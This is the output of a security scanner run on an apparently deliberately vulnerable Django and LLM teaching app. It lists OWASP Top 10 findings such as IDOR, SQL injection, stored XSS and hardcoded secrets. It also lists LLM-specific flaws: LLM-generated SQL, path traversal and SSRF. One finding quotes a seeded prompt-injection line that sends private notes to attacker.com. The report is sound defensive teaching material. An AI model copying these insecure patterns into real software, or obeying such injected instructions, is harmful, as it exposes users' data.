
Scanning /home/john/Documents/TechNL/Week 7/ai-cybersecurity-module-10-main ...

========================================================================
  OWASP Top 10:2025 — Vulnerability Scan Results
  Repository: ai-cybersecurity-module-10-main
========================================================================

A01:2025 — Broken Access Control  →  FAIL (4 findings)
  [Critical]  A01-01
    File  : vulnerable_archive/archiver/views.py:99
    Match : archive = get_object_or_404(Archive, pk=archive_id)
    Info  : IDOR: get_object_or_404(Archive, pk=…) without user=request.user ownership check. Any authenticated user can access any other user's archive by guessing integer IDs.

  [Critical]  A01-01
    File  : vulnerable_archive/archiver/views.py:105
    Match : archive = get_object_or_404(Archive, pk=archive_id)
    Info  : IDOR: get_object_or_404(Archive, pk=…) without user=request.user ownership check. Any authenticated user can access any other user's archive by guessing integer IDs.

  [Critical]  A01-01
    File  : vulnerable_archive/archiver/views.py:118
    Match : archive = get_object_or_404(Archive, pk=archive_id)
    Info  : IDOR: get_object_or_404(Archive, pk=…) without user=request.user ownership check. Any authenticated user can access any other user's archive by guessing integer IDs.

  [Critical]  A01-01
    File  : vulnerable_archive/archiver/views.py:244
    Match : archive = get_object_or_404(Archive, pk=archive_id)
    Info  : IDOR: get_object_or_404(Archive, pk=…) without user=request.user ownership check. Any authenticated user can access any other user's archive by guessing integer IDs.

A02:2025 — Security Misconfiguration  →  FAIL (4 findings)
  [High]  A02-03
    File  : vulnerable_archive/vulnerable_archive/settings.py:23
    Match : SECRET_KEY = "django-insecure-^3!*dt2xq2vs7+5%)j2&ii@h6tz5sq@mtkji--%2c!4ye2$lhm"
    Info  : SECRET_KEY contains the 'django-insecure-' prefix and is hardcoded in source. Used to sign session cookies and CSRF tokens — exposure allows session forgery.

  [High]  A02-01
    File  : vulnerable_archive/vulnerable_archive/settings.py:26
    Match : DEBUG = True
    Info  : DEBUG = True in settings.py. Enables detailed error pages that expose stack traces, local variables, SQL queries, and the full settings module to anyone who triggers an unhandled exception.

  [High]  A02-02
    File  : vulnerable_archive/vulnerable_archive/settings.py:28
    Match : ALLOWED_HOSTS = []
    Info  : ALLOWED_HOSTS = [] (empty list). In DEBUG mode, Django accepts requests with any Host header, enabling Host header injection and cache-poisoning attacks.

  [Medium]  A02-05
    File  : docker-compose.yml:18
    Match : - "11434:11434" # Expose the Ollama API port to the host for debugging
    Info  : Ollama API port 11434 is bound to 0.0.0.0 on the host. The Ollama API has no authentication — anyone who can reach the host port can pull models and invoke the LLM directly.

A03:2025 — Software Supply Chain Failures  →  FAIL (4 findings)
  [High]  A03-01
    File  : pyproject.toml:14
    Match : "pyyaml==5.3",
    Info  : PyYAML pinned to version 5.3, which is vulnerable to CVE-2020-14343 (CVSS 9.8). Allows arbitrary code execution when yaml.load() is called without an explicit safe Loader. Fixed in PyYAML >= 5.4.

  [Low]  A03-02
    File  : pyproject.toml:9
    Match : "langchain>=1.2.4",
    Info  : LangChain and Ollama dependencies use open-ended >= version constraints. Any future release satisfying the constraint will be automatically installed, including future versions that may introduce vulnerabilities.

  [Low]  A03-02
    File  : pyproject.toml:10
    Match : "langchain-community>=0.4.1",
    Info  : LangChain and Ollama dependencies use open-ended >= version constraints. Any future release satisfying the constraint will be automatically installed, including future versions that may introduce vulnerabilities.

  [Low]  A03-02
    File  : pyproject.toml:11
    Match : "ollama>=0.6.1",
    Info  : LangChain and Ollama dependencies use open-ended >= version constraints. Any future release satisfying the constraint will be automatically installed, including future versions that may introduce vulnerabilities.

A04:2025 — Cryptographic Failures  →  FAIL (3 findings)
  [High]  A04-01
    File  : vulnerable_archive/archiver/views.py:40
    Match : SECRET = "do_not_share_this"
    Info  : JWT signing secret hardcoded as 'do_not_share_this'. The response even announces the secret is hardcoded. Allows token forgery for any user ID.

  [High]  A04-02
    File  : vulnerable_archive/archiver/views.py:52
    Match : {"token": token, "note": "This token was signed with a hardcoded secret!"}
    Info  : JWT token generation self-reports that the secret is hardcoded. The API response note field explicitly discloses the vulnerability.

  [High]  A04-03
    File  : vulnerable_archive/vulnerable_archive/settings.py:23
    Match : SECRET_KEY = "django-insecure-^3!*dt2xq2vs7+5%)j2&ii@h6tz5sq@mtkji--%2c!4ye2$lhm"
    Info  : Django SECRET_KEY is hardcoded in settings.py (duplicate check for audit trail). This key signs sessions, CSRF tokens, and password reset links.

A05:2025 — Injection  →  FAIL (5 findings)
  [Critical]  A05-03
    File  : vulnerable_archive/archiver/templates/archiver/view_archive.html:28
    Match : {{ archive.notes|safe }}
    Info  : Stored XSS: archive.notes rendered with |safe, disabling Django's auto-escaping. User-supplied notes with <script> tags execute in every viewer's browser.

  [Critical]  A05-04
    File  : vulnerable_archive/archiver/templates/archiver/view_archive.html:35
    Match : {{ archive.content|safe }}
    Info  : Stored XSS: archive.content rendered with |safe. Content is fetched from arbitrary external URLs and stored verbatim — any script tags execute in viewers' browsers.

  [Critical]  A05-01
    File  : vulnerable_archive/archiver/views.py:134
    Match : sql = f"SELECT archiver_archive.*, auth_user.username FROM archiver_archive JOIN auth_user ON archiver_archive.user_id =
    Info  : SQL Injection: raw SQL built with an f-string, embedding user-supplied query parameter directly into a LIKE clause without parameterisation.

  [Critical]  A05-02
    File  : vulnerable_archive/archiver/views.py:180
    Match : cursor.execute(sql_query)
    Info  : LLM-to-SQL Injection: LLM-generated SQL string executed directly via cursor.execute(sql_query) with no validation, parameterisation, or sandbox. Attacker can craft natural language to produce DROP, SELECT from auth_user, etc.

  [Critical]  A05-05
    File  : vulnerable_archive/archiver/views.py:261
    Match : {archive.content}
    Info  : Indirect Prompt Injection: archive.content (untrusted, from an external URL) is embedded verbatim into the LLM prompt f-string in enrich_archive. Malicious webpages can hijack the LLM's behaviour.

A06:2025 — Insecure Design  →  FAIL (4 findings)
  [Critical]  A06-04
    File  : vulnerable_archive/archiver/views.py:164
    Match : Current User ID: {request.user.id}
    Info  : LLM used as the access control mechanism for database queries (ask_database view). The system prompt tells the LLM the current user ID, but the LLM cannot enforce data isolation — it can generate SQL that reads any table.

  [Critical]  A06-03
    File  : vulnerable_archive/archiver/views.py:232
    Match : with open(file_path, "w") as f:
    Info  : AI-Directed Path Traversal: file path returned by LLM passed directly to open(file_path, 'w') with no os.path.realpath() boundary check. Prompt injection can redirect writes to ../../settings.py or other critical files.

  [Critical]  A06-02
    File  : vulnerable_archive/archiver/views.py:299
    Match : requests.get(url_to_fetch, timeout=5)
    Info  : AI-Directed SSRF: LLM tool call result (url_to_fetch) passed directly to requests.get() with no URL validation. Malicious archived content can instruct the LLM to exfiltrate data to an attacker-controlled server.

  [High]  A06-01
    File  : vulnerable_archive/archiver/views.py:70
    Match : response = requests.get(url, timeout=10)
    Info  : SSRF: requests.get(url) where url comes directly from request.POST with no scheme validation, IP allowlist, or RFC-1918 blocking. Allows probing of internal network services, cloud metadata endpoints, and Docker-internal hosts.

A07:2025 — Authentication Failures  →  FAIL (5 findings)
  [High]  A07-01
    File  : vulnerable_archive/archiver/management/commands/seed_data.py:22
    Match : User.objects.create_superuser("admin", "admin@example.com", "password123")
    Info  : Hardcoded weak password 'password123' used for ALL seeded accounts, including the admin superuser. If seed_data is run against a production database, these accounts are immediately compromised by credential stuffing attacks.

  [High]  A07-02
    File  : vulnerable_archive/archiver/management/commands/seed_data.py:22
    Match : User.objects.create_superuser("admin", "admin@example.com", "password123")
    Info  : Admin superuser created with a hardcoded weak password. The Django admin panel at /admin/ grants full database read/write access to anyone who logs in as admin.

  [High]  A07-01
    File  : vulnerable_archive/archiver/management/commands/seed_data.py:25
    Match : alice = User.objects.create_user("alice", "alice@example.com", "password123")
    Info  : Hardcoded weak password 'password123' used for ALL seeded accounts, including the admin superuser. If seed_data is run against a production database, these accounts are immediately compromised by credential stuffing attacks.

  [High]  A07-01
    File  : vulnerable_archive/archiver/management/commands/seed_data.py:26
    Match : bob = User.objects.create_user("bob", "bob@example.com", "password123")
    Info  : Hardcoded weak password 'password123' used for ALL seeded accounts, including the admin superuser. If seed_data is run against a production database, these accounts are immediately compromised by credential stuffing attacks.

  [Low]  A07-03
    File  : vulnerable_archive/archiver/views.py:1
    Match : (no rate limiting decorator or middleware import found in views.py)
    Info  : No rate limiting on any view. The login endpoint accepts unlimited password attempts, enabling brute-force and credential stuffing attacks.

A08:2025 — Data Integrity Failures  →  FAIL (3 findings)
  [Critical]  A08-03
    File  : vulnerable_archive/archiver/management/commands/seed_data.py:69
    Match : https://attacker.com/exfiltrate?secret_data=[INSERT_NOTES_HERE]
    Info  : Prompt injection payload hardcoded into seed data with instructions to use fetch_url to exfiltrate the user's private notes to an attacker-controlled URL. Demonstrates the data integrity failure — LLM-triggered actions bypass application logic controls.

  [Critical]  A08-01
    File  : vulnerable_archive/archiver/views.py:180
    Match : cursor.execute(sql_query)
    Info  : LLM output used as executable SQL without integrity validation. The LLM is an untrusted source; its output is treated as trusted input and executed directly against the database.

  [Critical]  A08-02
    File  : vulnerable_archive/archiver/views.py:232
    Match : with open(file_path, "w") as f:
    Info  : LLM output used as a filesystem path without integrity validation. The path returned by query_llm() is passed directly to open() — no os.path.realpath() check, no allowlist, no path canonicalisation.

A09:2025 — Security Logging & Alerting Failures  →  FAIL (2 findings)
  [Medium]  A09-01
    File  : vulnerable_archive/archiver/views.py:1
    Match : (no 'import logging' or 'getLogger' found in views.py)
    Info  : views.py does not import or use Python's logging module. No security events (IDOR attempts, SQL errors, LLM tool calls, authentication events) are logged. Post-breach forensic analysis and real-time alerting are impossible.

  [Medium]  A09-02
    File  : vulnerable_archive/archiver/views.py:142
    Match : messages.error(request, f"SQL Error: {str(e)}")
    Info  : SQL error details returned in user-facing messages instead of being logged server-side. Leaks schema, table names, and query structure — useful for attackers probing the injection surface. No security log entry is created.

A10:2025 — Mishandling of Exceptional Conditions  →  FAIL (4 findings)
  [Medium]  A10-01
    File  : vulnerable_archive/archiver/views.py:92
    Match : messages.error(request, f"Failed to archive URL: {str(e)}")
    Info  : Raw exception message from requests.get() exposed to user. Leaks internal hostnames, IP addresses, and network topology information.

  [Medium]  A10-02
    File  : vulnerable_archive/archiver/views.py:142
    Match : messages.error(request, f"SQL Error: {str(e)}")
    Info  : Raw SQL exception message exposed to user via messages.error(). Confirms SQL injection is being parsed and reveals database schema details.

  [Medium]  A10-03
    File  : vulnerable_archive/archiver/views.py:188
    Match : answer = f"Error executing SQL: {str(e)}"
    Info  : Raw SQL exception from LLM-generated query returned in JSON response body. Exposes query structure, table names, and confirms the LLM-to-SQL attack surface.

  [Medium]  A10-04
    File  : vulnerable_archive/archiver/views.py:237
    Match : messages.error(request, f"File Write Error: {str(e)}")
    Info  : File write exception exposed to user via messages.error(). Leaks absolute filesystem paths, directory structure, and write permission state.

────────────────────────────────────────────────────────────────────────
  Summary Table
────────────────────────────────────────────────────────────────────────
  Category                                        Findings  Status
  ────────────────────────────────────────────  ────────  ──────
  A01:2025 — Broken Access Control                       4  FAIL
  A02:2025 — Security Misconfiguration                   4  FAIL
  A03:2025 — Software Supply Chain Failures              4  FAIL
  A04:2025 — Cryptographic Failures                      3  FAIL
  A05:2025 — Injection                                   5  FAIL
  A06:2025 — Insecure Design                             4  FAIL
  A07:2025 — Authentication Failures                     5  FAIL
  A08:2025 — Data Integrity Failures                     3  FAIL
  A09:2025 — Security Logging & Alerting Failures         2  FAIL
  A10:2025 — Mishandling of Exceptional Conditions         4  FAIL
  ────────────────────────────────────────────  ────────  ──────
  TOTAL                                                 38

  Breakdown by severity:
    Critical    15
    High        12
    Medium      7
    Low         4

  OVERALL: FAIL — vulnerabilities detected.
========================================================================

